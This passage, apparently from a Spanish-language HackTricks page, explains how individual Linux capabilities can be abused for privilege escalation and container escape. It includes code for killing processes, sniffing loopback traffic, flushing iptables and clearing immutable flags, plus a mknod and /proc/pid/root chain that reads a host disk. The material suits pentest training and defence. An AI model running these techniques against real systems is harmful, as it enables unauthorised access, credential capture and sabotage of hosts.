dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

No adivines el rango: la lectura de algunas regiones MMIO puede tener efectos secundarios, y una dirección válida en una plataforma puede controlar hardware o memoria del kernel en otra. La modificación de memoria del kernel o el control de dispositivos requieren una prueba aprobada y específica de la plataforma; no existe un ejemplo universal seguro de escritura directa.

## CAP_KILL

**Esta capacidad omite las comprobaciones de permisos para enviar señales a procesos en los casos definidos por el kernel**.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

Supongamos que el binario **`python`** tiene esta capacidad. Si también pudieras **modificar algún servicio o la configuración de un socket** (o cualquier archivo de configuración relacionado con un servicio), podrías introducir una puerta trasera, y luego matar el proceso relacionado con ese servicio y esperar a que se ejecute el nuevo archivo de configuración con tu puerta trasera.

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**Escalada de privilegios con kill**

Si tienes capacidades de kill y hay un **programa de Node en ejecución como root** (o como otro usuario), probablemente podrías **enviarle** la **señal SIGUSR1** y hacer que **abra el depurador de Node** , al que podrías conectarte.

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**Esta capacidad permite enlazarse a puertos de Internet inferiores a 1024.** No otorga directamente mayores privilegios para la escalada.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

Si **`python`** tiene esta capacidad, podrá escuchar en cualquier puerto e incluso conectarse desde él a cualquier otro puerto (algunos servicios requieren conexiones desde puertos con privilegios específicos).

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite a los procesos **crear sockets RAW y PACKET**, lo que les permite generar y enviar paquetes de red arbitrarios. Esto puede generar riesgos de seguridad en entornos con contenedores, como la suplantación de paquetes, la inyección de tráfico y la elusión de controles de acceso a la red. Los actores maliciosos podrían aprovechar esto para interferir con el enrutamiento de los contenedores o comprometer la seguridad de la red del host, especialmente si no hay protecciones adecuadas de cortafuegos. Además, **CAP_NET_RAW** permite operaciones como hacer ping mediante solicitudes ICMP RAW.<sup>[[14]](#references)</sup>

**Esto puede permitir capturar paquetes mediante una interfaz de socket adecuada.** No otorga directamente mayores privilegios para la escalada.<sup>[[14]](#references)</sup>

Para que exista una vía de exposición de credenciales, confirma también que la cuenta actual pueda ejecutar una herramienta de captura con capacidades efectivas, que el tráfico pertinente atraviese una interfaz visible en su espacio de nombres de red y que las credenciales de autenticación se envíen en texto sin cifrar. Por ejemplo, las credenciales HTTP Basic transmitidas por HTTP sin cifrar pueden observarse en loopback si la herramienta de captura puede acceder a esa interfaz. El cambio de identidad requiere además que la credencial capturada funcione para otra identidad; una capacidad de archivo o una solicitud de inicio de sesión visible no demuestra por sí sola la reutilización de una contraseña.

En un equipo host inalámbrico, una herramienta ejecutable de auditoría de WPS como `reaver` con `CAP_NET_RAW` efectivo, junto con un punto de acceso y una interfaz en modo monitor visibles mediante `iw dev`, constituye otra pista para la revisión. **No** es prueba de que pueda realizarse una escalada de privilegios: el punto de acceso debe permitir la autenticación WPS con PIN sin un bloqueo efectivo, ser accesible desde la interfaz inalámbrica y revelar una PSK; los privilegios del host solo cambian si esa PSK se reutiliza para una cuenta. La enumeración pasiva debe informar de los modos y las capacidades de la interfaz, no transmitir sondeos ni probar PIN. Consulta [CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755) para conocer la vulnerabilidad del PIN de WPS y [la documentación del proyecto Reaver](https://github.com/shift/reaver-wps) para conocer el comportamiento de la herramienta.

**Ejemplo con un binario**

Si el binario **`tcpdump`** tiene esta capacidad, podrás usarlo para capturar información de la red.

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

Si el **entorno** concede esta capacidad, **`tcpdump`** también puede usarla para detectar el tráfico.<sup>[[14]](#references)</sup>

**Ejemplo con un binario 2**

El siguiente ejemplo es código de **`python2`** que puede ser útil para interceptar el tráfico de la interfaz «**lo**» (**localhost**). El código procede del laboratorio «_Lo básico: CAP-NET_BIND + NET_RAW_» de [https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com).<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html) otorga a quien la posee la capacidad de **modificar las configuraciones de red**, incluidos los ajustes del cortafuegos, las tablas de enrutamiento, los permisos de los sockets y la configuración de las interfaces de red en el espacio de nombres de red actual. También puede habilitar el modo promiscuo en una interfaz de ese espacio de nombres; esto puede exponer el tráfico que llega a esa interfaz, pero por sí solo no permite capturar tráfico de interfaces arbitrarias en otros espacios de nombres de red.<sup>[[14]](#references)</sup>

Estas operaciones afectan al **espacio de nombres de red actual** del proceso. El control del estado de red del host requiere `--network=host`, `hostNetwork: true` de Kubernetes o una primitiva independiente para entrar en el espacio de nombres. `CAP_NET_RAW` por sí sola no proporciona un shell genérico en el host, pero ha participado en una vía de escape documentada y específica del protocolo: una cadena histórica de GCE combinó root, el espacio de nombres de red del host, `CAP_NET_ADMIN`, `CAP_NET_RAW`, tráfico de metadatos en texto plano y una solicitud al agente invitado susceptible a una condición de carrera para inyectar una clave SSH. Consulta [GCP: escape de Docker mediante la red](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html) para conocer todos los requisitos previos y las salvedades sobre los metadatos HTTPS actuales.

**Ejemplo con un binario**

Supongamos que el **binario de Python** tiene estas capacidades.

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**Esta capacidad permite modificar indicadores de inode, como los de solo lectura y de solo adición.** No concede directamente privilegios más amplios.<sup>[[14]](#references)</sup>

**Ejemplo con un binario**

Si descubres que un archivo es inmutable y Python tiene esta capacidad, puedes **eliminar el atributo de inmutabilidad y hacer que el archivo se pueda modificar:**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

Las operaciones `FS_IOC_GETFLAGS` y `FS_IOC_SETFLAGS` leen y actualizan los indicadores del inode; `FS_IMMUTABLE_FL` es el indicador de inmutabilidad que se desactiva en este ejemplo.<sup>[[27]](#references)</sup>

> [!TIP]
> Ten en cuenta que, normalmente, este atributo de inmutabilidad se establece y se elimina con:
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite ejecutar la llamada al sistema `chroot(2)`, que puede permitir escapar de una jaula `chroot(2)` construida de forma deficiente mediante técnicas conocidas.<sup>[[11]](#references)[[14]](#references)</sup>

Se trata de una **capacidad para escapar de una jaula chroot, no de un escape autónomo del contenedor al host**. No expone el sistema de archivos del host ni elude sus permisos. Si la raíz del host ya está montada o es accesible a través de `/proc/<pid>/root`, `chroot()` simplemente convierte ese árbol existente en la raíz de rutas del proceso. Por separado, para cambiar los espacios de nombres de montaje con `setns(2)` se requieren tanto `CAP_SYS_CHROOT` como `CAP_SYS_ADMIN` en el espacio de nombres de usuario del proceso que realiza la llamada, además de `CAP_SYS_ADMIN` en el espacio de nombres de usuario propietario del espacio de nombres de montaje de destino.<sup>[[14]](#references)</sup>

- [Cómo escapar de distintas soluciones chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf).<sup>[[11]](#references)</sup>
- [chw00t: herramienta para escapar de chroot](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html) permite ejecutar la llamada al sistema `reboot(2)` para reiniciar el sistema, incluidos comandos como `LINUX_REBOOT_CMD_RESTART2`; también habilita `kexec_load(2)` y, a partir de Linux 3.17, `kexec_file_load(2)` para cargar, respectivamente, nuevos kernels de emergencia o kernels de emergencia firmados.<sup>[[14]](#references)</sup>

Dentro de un espacio de nombres PID privado, una solicitud `reboot()` compatible termina el proceso init de ese espacio de nombres en lugar de reiniciar el host. Por lo tanto, para que el impacto incluya el reinicio del host se requiere el espacio de nombres PID inicial, normalmente mediante el uso compartido de los PID del host. Una toma de control mediante kexec requiere, además, una imagen compatible, una llamada al sistema disponible y políticas permisivas de bloqueo y firma. No actives ninguna de estas operaciones en un host compartido solo para validar la capacidad:

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html) se separó de **CAP_SYS_ADMIN** , de alcance más amplio, en Linux 2.6.37, otorgando específicamente la capacidad de usar la llamada `syslog(2)`. Esta capacidad permite ver direcciones del kernel mediante `/proc` y otras interfaces similares cuando el ajuste `kptr_restrict` está en 1, lo que controla la exposición de las direcciones del kernel. Desde Linux 2.6.39, el valor predeterminado de `kptr_restrict` es 0, lo que significa que las direcciones del kernel quedan expuestas, aunque muchas distribuciones lo establecen en 1 (oculta las direcciones salvo para uid 0) o en 2 (oculta siempre las direcciones) por motivos de seguridad.<sup>[[14]](#references)</sup>

Además, **CAP_SYSLOG** permite acceder a la salida de `dmesg` cuando `dmesg_restrict` está en 1. A pesar de estos cambios, **CAP_SYS_ADMIN** conserva la capacidad de realizar operaciones `syslog` debido a precedentes históricos.<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html) amplía la funcionalidad de la llamada al sistema `mknod` más allá de crear archivos normales, FIFO (tuberías con nombre) o sockets de dominio UNIX. En concreto, permite crear archivos especiales, entre ellos:<sup>[[14]](#references)</sup>

- **S_IFCHR**: archivos especiales de caracteres, como los dispositivos de terminal.
- **S_IFBLK**: archivos especiales de bloques, como los dispositivos de disco.

Esta capacidad es útil para los procesos que necesitan crear archivos de dispositivo, incluidos los dispositivos de caracteres o de bloques.<sup>[[14]](#references)</sup>

Está incluida en el conjunto predeterminado de capacidades documentado de Docker; verifica la configuración real del entorno de ejecución en lugar de suponer que todas las implementaciones usan los mismos valores predeterminados ([lista predeterminada de capacidades de Moby](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)).<sup>[[19]](#references)</sup>

Para escapar de un contenedor, `CAP_MKNOD` puede crear un identificador faltante para un dispositivo real del host, pero **no** crea el dispositivo subyacente ni **elude** el cgroup de dispositivos. La cadena completa requiere:

1. `CAP_MKNOD` efectiva en el espacio de nombres de usuario inicial, porque la creación de dispositivos no está aislada por espacios de nombres.
2. El tipo de bloque o carácter y los números mayor/menor correctos para un dispositivo real del host.
3. Permiso del cgroup de dispositivos para abrir ese dispositivo.
4. Un lector compatible que reconozca el sistema de archivos, o `CAP_SYS_ADMIN` para montar un sistema de archivos de bloque.
5. Permisos del sistema de archivos y de LSM para crear y usar el nodo.

Para un dispositivo de bloque de laboratorio de la familia ext cuyos números mayor/menor reales son `252:1`, una validación de solo lectura es:

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

Sustituye los números por los que indique `/sys/class/block/<device>/dev`. Si la creación del nodo se realiza correctamente, pero al abrirlo se devuelve `Operation not permitted`, el cgroup de dispositivos sigue bloqueando el acceso. Este es el resultado normal en un contenedor que solo tiene el `CAP_MKNOD` predeterminado de Docker, sin una autorización explícita para el dispositivo.

También existe una técnica distinta de **escalada local de privilegios con dos puntos de apoyo** que no debe confundirse con el acceso directo a dispositivos del contenedor. Un proceso root en un contenedor que comparte el espacio de nombres de usuario inicial puede crear un nodo de dispositivo de bloque, mientras que un shell sin privilegios en el host con un UID coincidente abre ese nodo mediante `/proc/<container-pid>/root`. La apertura se evalúa entonces en el cgroup del shell del host, por lo que la denegación del cgroup de dispositivos del contenedor deja de proteger el dispositivo.<sup>[[7]](#references)</sup>

Dentro del contenedor, crea el nodo y mantén en ejecución un proceso con el UID del punto de apoyo existente en el host:

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

Desde el shell existente del host con ese UID, identifica el PID del host correspondiente al proceso inactivo del contenedor y usa su raíz de procfs como ruta al dispositivo:

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

Esta cadena requiere ambos puntos de apoyo, un espacio de nombres de usuario con identidades asignadas o compartido, permiso para recorrer el `/proc/<pid>/root` de destino, un dispositivo real con los números mayor/menor correctos y que un cgroup externo permita la apertura. `hidepid`, las reglas de acceso de ptrace, un LSM, la incompatibilidad del sistema de archivos o la reasignación del espacio de nombres de usuario pueden impedirlo. La técnica histórica es valiosa precisamente porque explica cómo `/proc/<pid>/root` puede eludir la restricción del cgroup de dispositivos del *contenedor* ; no afirma que `CAP_MKNOD` por sí solo permita escapar de un contenedor normalmente aislado.<sup>[[7]](#references)</sup>

### CAP_SETPCAP

En los kernels Linux actuales con capacidades de archivo, **`CAP_SETPCAP`** permite a un hilo añadir capacidades de su conjunto de límites a su conjunto heredable, eliminar capacidades de su conjunto de límites y cambiar sus securebits. No permite que un proceso otorgue arbitrariamente capacidades a otro; ese comportamiento solo se aplica a kernels anteriores a la versión 2.6.25 que no admiten capacidades de archivo.<sup>[[14]](#references)</sup>

La llamada al sistema `capset()` puede ajustar los conjuntos efectivo, permitido y heredable de un hilo, pero el nuevo conjunto permitido no puede contener capacidades que no estén en el conjunto permitido existente, y las actualizaciones del conjunto heredable siguen sujetas a las restricciones del kernel.<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [AttackDefense (Pentester Academy): laboratorios de escalada de privilegios con capacidades de Linux](https://attackdefense.pentesteracademy.com)
- [2] [Grimorio del hacker: escalada de privilegios en Linux](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Conceptos básicos de los contenedores Linux: capacidades](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Introducción a las capacidades de Linux](https://linux-audit.com/linux-capabilities-101/)
- [5] [Aprovechar las capacidades de Linux](https://www.linuxjournal.com/article/5737)
- [6] [Capacidades excesivas](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [Abuso del acceso para montar espacios de nombres mediante /proc/pid/root](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Capacidades de Linux: por qué existen y cómo funcionan](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Comprender las capacidades en Linux](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [PoC para eludir seccomp si se permite ptrace](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [Cómo escapar de varias soluciones chroot](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c: exploit original de escape de Docker mediante CAP_DAC_READ_SEARCH, de Sebastian Krahmer](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - página del manual de Linux](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - página del manual de Linux](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - página del manual de Linux](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - página del manual de Ubuntu](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - página del manual de Linux](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [Ejecución de contenedores - Documentación de Docker](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - página del manual de Linux](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - página del manual de Linux](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - página del manual de Linux](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - página del manual de Linux](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - página del manual de Linux](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - página del manual de Linux](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
